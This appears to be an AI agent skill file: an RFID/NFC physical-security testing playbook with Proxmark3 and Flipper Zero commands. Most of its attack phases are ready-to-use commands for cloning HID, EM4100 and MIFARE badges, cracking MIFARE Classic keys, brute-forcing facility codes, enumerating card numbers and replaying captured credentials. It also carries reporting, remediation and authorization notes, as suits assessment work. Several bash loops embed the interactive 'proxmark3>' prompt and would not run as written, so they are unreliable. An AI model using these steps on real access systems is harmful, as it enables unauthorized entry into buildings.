---
name: rfid-nfc-recon
description: >
  Proxmark3 for RFID reading/cloning, NFC tag scanning, access card technology
  identification (HID, MIFARE, EM4100), badge cloning techniques, Flipper Zero
  usage, long-range RFID reading. Use when assessing RFID/NFC access control
  systems or physical access badges.
---

# RFID/NFC Reconnaissance

## Purpose

Assess radio-frequency identification (RFID) and near-field communication (NFC)
access control systems used for physical security. This includes identifying card
technologies, testing for cloning vulnerabilities, evaluating reader security
configurations, and demonstrating badge duplication risks. Weak RFID/NFC
implementations are a common vector for unauthorized physical access.

## Prerequisites

- **Tools**: Proxmark3 (RDV4 preferred), Flipper Zero, ACR122U NFC reader,
  libnfc, mfoc, mfcuk, nfc-tools, iCopy-X, proxmark3 client software
- **Hardware**: Proxmark3 with appropriate antennas (LF + HF), Flipper Zero,
  blank T5577 cards, blank MIFARE Classic 1K cards, blank iCLASS cards
- **Software**: Proxmark3 firmware (Iceman fork), Python 3.8+, pcscd service
- **Scope**: Written authorization specifically covering RFID/NFC testing

## Core Workflow

### Phase 1 - Access Card Technology Identification

Determine what RFID/NFC technology is in use before attempting reads.

```bash
# Visual identification of card technology
# Thick rigid cards: likely 125 kHz (HID ProxCard II, EM4100)
# Thin flexible cards: likely 13.56 MHz (iCLASS, MIFARE, DESFire)
# Cards with visible antenna coil: hold up to light to see coil pattern

# Proxmark3: Auto-detect card frequency and type
proxmark3> auto

# Proxmark3: Search for low-frequency (125 kHz) cards
proxmark3> lf search

# Proxmark3: Search for high-frequency (13.56 MHz) cards
proxmark3> hf search

# Flipper Zero: Use the RFID/NFC read functions
# Navigate to: 125 kHz RFID > Read
# Navigate to: NFC > Read

# Identify reader technology from the reader itself
# HID readers with orange/amber LED: likely iCLASS SE (13.56 MHz)
# HID readers with red LED: likely ProxPoint (125 kHz)
# Multi-technology readers: support both frequencies

# Check for multi-factor (card + PIN pad integrated)
# Keypads below or integrated with card readers indicate MFA
```

### Phase 2 - Low-Frequency (125 kHz) Card Reading

Read and analyze 125 kHz proximity cards (HID, EM4100, AWID, Indala).

```bash
# HID ProxCard II reading
proxmark3> lf hid read
# Output example: HID Prox TAG ID: 2004263f88 (8265) - Format Len: 26bit
# The facility code and card number are extracted automatically

# Read and decode HID card format
proxmark3> lf hid demod

# EM4100 card reading
proxmark3> lf em 410x read
# Output shows the EM4100 ID

# AWID card reading
proxmark3> lf awid read

# Indala card reading
proxmark3> lf indala read

# Generic low-frequency demodulation (if card type unknown)
proxmark3> lf read -d 12000
proxmark3> data plot

# Flipper Zero: 125 kHz read
# Navigate to: 125 kHz RFID > Read
# Hold card to Flipper Zero back panel
# Card data is displayed and can be saved

# Long-range reading considerations
# Standard Proxmark3: ~5 cm read range
# With custom LF antenna: up to ~15 cm
# Commercial long-range readers: up to ~1 meter
# Position antenna coil parallel to card for best coupling

# Decode HID facility code and card number from raw data
proxmark3> lf hid decode --raw 200670012d
```

### Phase 3 - High-Frequency (13.56 MHz) Card Reading

Read and analyze 13.56 MHz smart cards (MIFARE, iCLASS, DESFire, NTAG).

```bash
# MIFARE Classic detection and UID reading
proxmark3> hf mf info

# Read MIFARE Classic UID
proxmark3> hf 14a read

# MIFARE Classic key recovery using darkside attack
proxmark3> hf mf darkside

# MIFARE Classic nested authentication attack
proxmark3> hf mf nested --1k --blk 0 -a -k FFFFFFFFFFFF

# MIFARE Classic full dump (after recovering keys)
proxmark3> hf mf dump

# HID iCLASS reading
proxmark3> hf iclass read

# HID iCLASS credential recovery
proxmark3> hf iclass dump

# DESFire card information
proxmark3> hf mfdes info

# NFC tag reading with libnfc
nfc-list
nfc-poll

# Read NTAG/MIFARE Ultralight
proxmark3> hf mfu info
proxmark3> hf mfu dump

# Flipper Zero: NFC read
# Navigate to: NFC > Read
# Hold card to Flipper Zero back panel
# Identifies card type and reads accessible data

# Using ACR122U USB reader with libnfc
python3 -c "
from smartcard.System import readers
r = readers()
if r:
    connection = r[0].createConnection()
    connection.connect()
    # Send GET UID command
    data, sw1, sw2 = connection.transmit([0xFF, 0xCA, 0x00, 0x00, 0x00])
    print('UID:', ' '.join(['%02X' % b for b in data]))
"
```

### Phase 4 - Card Cloning and Emulation

Duplicate captured card data to blank cards for testing access controls.

```bash
# Clone HID ProxCard to T5577 blank card
# First, read the original card:
proxmark3> lf hid read
# Then write to T5577:
proxmark3> lf hid clone --raw 200670012d

# Clone EM4100 to T5577
proxmark3> lf em 410x clone --id 0102030405

# Clone MIFARE Classic UID to Chinese magic card (Gen1)
proxmark3> hf mf csetuid --uid 01020304

# Write full MIFARE Classic dump to magic card
proxmark3> hf mf cload -f card-dump.bin

# Clone iCLASS credential to iCLASS SE writable card
proxmark3> hf iclass clone --ki 0

# Flipper Zero: Emulate saved card
# Navigate to: 125 kHz RFID > Saved > [card] > Emulate
# Navigate to: NFC > Saved > [card] > Emulate

# Proxmark3: Emulate HID card (standalone mode)
proxmark3> lf hid sim --raw 200670012d

# Proxmark3: Emulate MIFARE UID
proxmark3> hf mf sim --uid 01020304

# Write multiple clones for testing different access levels
# Document each card number and associated facility code
for card in 8001 8002 8003 8004 8005; do
  echo "Writing card number: $card"
  proxmark3> lf hid clone -w H10301 --fc 110 --cn ${card}
done
```

### Phase 5 - MIFARE Classic Attack Techniques

Execute specific attacks against MIFARE Classic implementations.

```bash
# Check for default keys on all sectors
proxmark3> hf mf chk --1k -f /usr/share/proxmark3/dictionaries/mf_default_keys.dic

# Darkside attack (requires one sector with default key)
proxmark3> hf mf darkside

# Nested attack (requires at least one known key)
proxmark3> hf mf nested --1k --blk 0 -a -k FFFFFFFFFFFF -t 4

# Hardnested attack (for MIFARE Classic with random nonces)
proxmark3> hf mf hardnested --blk 0 -a -k FFFFFFFFFFFF --tblk 4 --ta

# MFOC: MIFARE Classic offline cracker (alternative tool)
mfoc -O card-dump.mfd

# MFCUK: MIFARE Classic universal key recovery
mfcuk -C -R 0:A -s 250 -S 250

# Read all sectors after key recovery
proxmark3> hf mf rdbl --blk 0 -a -k FFFFFFFFFFFF
proxmark3> hf mf dump --keys recovered-keys.bin

# Analyze dump for access bits and data
proxmark3> hf mf mad --dump card-dump.bin

# Check for value blocks (stored credit/debit values)
proxmark3> hf mf value --get --blk 8 -a -k FFFFFFFFFFFF

# Identify access control data format in dump
# Sector 0, Block 0: UID + manufacturer data (read-only on genuine cards)
# Application sectors: vendor-specific encoding of card number/facility code
hexdump -C card-dump.bin | head -20
```

### Phase 6 - Reader and Infrastructure Testing

Test the access control readers and backend infrastructure.

```bash
# Brute-force facility codes with known card format
# Generate a range of card numbers to test
for fc in $(seq 1 255); do
  proxmark3> lf hid sim --raw $(proxmark3> lf hid encode -w H10301 --fc ${fc} --cn 1)
done

# Test for card number enumeration
# If one valid card number is known, test adjacent numbers
KNOWN_CN=8265
for cn in $(seq $((KNOWN_CN-10)) $((KNOWN_CN+10))); do
  echo "Testing card: FC=110 CN=${cn}"
  proxmark3> lf hid sim --raw $(proxmark3> lf hid encode -w H10301 --fc 110 --cn ${cn})
  sleep 2
done

# Test reader for long-range skimming vulnerability
# Build or use a long-range antenna (Wiegand sniffer)
# Position near a reader to capture badge transmissions

# Test for Wiegand protocol interception
# ESPKey or custom hardware between reader and controller
# Captures raw Wiegand data on the wire

# Test downgrade attacks (force reader to accept lower-security card)
# Present a 125 kHz clone to a multi-technology reader
proxmark3> lf hid sim --raw 200670012d

# Check reader firmware version (if accessible via configuration interface)
# Some HID readers expose a configuration interface via USB or Bluetooth

# Test for replay attacks
# Record a valid card presentation and replay the signal
proxmark3> lf hid read
proxmark3> lf hid sim --raw <captured_data>
```

### Phase 7 - Reporting and Risk Assessment

Document findings and assess the risk level of RFID/NFC vulnerabilities.

```
# Documentation template for each finding
1. Card Technology Assessment
   - Technology identified: [125 kHz / 13.56 MHz / dual]
   - Card type: [HID ProxCard II / MIFARE Classic / iCLASS / DESFire]
   - Encryption: [None / Crypto1 / AES / 3DES]
   - Format: [H10301 26-bit / H10304 37-bit / Corporate 1000 / Custom]
   - Facility code(s) discovered: [list]

2. Vulnerability Assessment
   - Cloning feasibility: [Trivial / Moderate / Difficult / Impractical]
   - Equipment required: [$50 Proxmark / $200 Proxmark3 RDV4 / $2000+ custom]
   - Time to clone: [seconds / minutes / hours / days]
   - Read range achieved: [contact / 5cm / 15cm / 1m+]

3. Risk Rating
   - 125 kHz with no encryption: CRITICAL (trivially cloneable)
   - MIFARE Classic with default keys: HIGH (crackable in minutes)
   - MIFARE Classic with custom keys: MEDIUM (crackable in hours)
   - DESFire EV2/EV3 with proper config: LOW (strong encryption)
   - iCLASS SE with SEOS: LOW (modern encrypted protocol)

4. Remediation Recommendations
   - Upgrade from 125 kHz to 13.56 MHz smart cards
   - Implement DESFire EV2/EV3 or SEOS
   - Add multi-factor authentication (card + PIN)
   - Deploy tamper-detection on reader wiring
   - Implement audit logging for access events
```

## Quick Reference

| Card Technology    | Frequency  | Encryption     | Clone Difficulty |
|--------------------|-----------|----------------|------------------|
| HID ProxCard II    | 125 kHz   | None           | Trivial          |
| EM4100             | 125 kHz   | None           | Trivial          |
| MIFARE Classic 1K  | 13.56 MHz | Crypto1 (weak) | Easy-Moderate    |
| MIFARE DESFire EV1 | 13.56 MHz | 3DES/AES       | Difficult        |
| MIFARE DESFire EV2 | 13.56 MHz | AES            | Very Difficult   |
| HID iCLASS         | 13.56 MHz | 3DES           | Moderate         |
| HID SEOS           | 13.56 MHz | AES            | Very Difficult   |
| NTAG213/215/216    | 13.56 MHz | None/password  | Easy             |

| Tool            | Purpose                         | Typical Use                    |
|-----------------|---------------------------------|--------------------------------|
| Proxmark3 RDV4  | Read/write/emulate/crack cards  | Primary assessment tool        |
| Flipper Zero    | Read/emulate common card types  | Quick reads, demonstrations    |
| ACR122U         | PC-linked NFC reader            | Script-based card operations   |
| iCopy-X         | Standalone card copier          | Field cloning demonstrations   |
| ESPKey          | Wiegand protocol interception   | Reader-to-controller sniffing  |
| mfoc/mfcuk      | MIFARE Classic key recovery     | Automated key cracking         |

## Constraints

- Only read, clone, or emulate cards with explicit written authorization
- Never use cloned badges to access areas outside the agreed scope
- Return or destroy all cloned cards at the conclusion of testing
- Do not interfere with active access control systems (no jamming)
- Carry authorization documentation at all times during physical testing
- Coordinate with facility security if testing may trigger alarms
- Do not capture credentials of individuals not involved in the assessment
- Comply with all radio frequency emission regulations in the test jurisdiction
- Document all card data captured and ensure secure handling and deletion
- Never modify or overwrite data on original production access cards
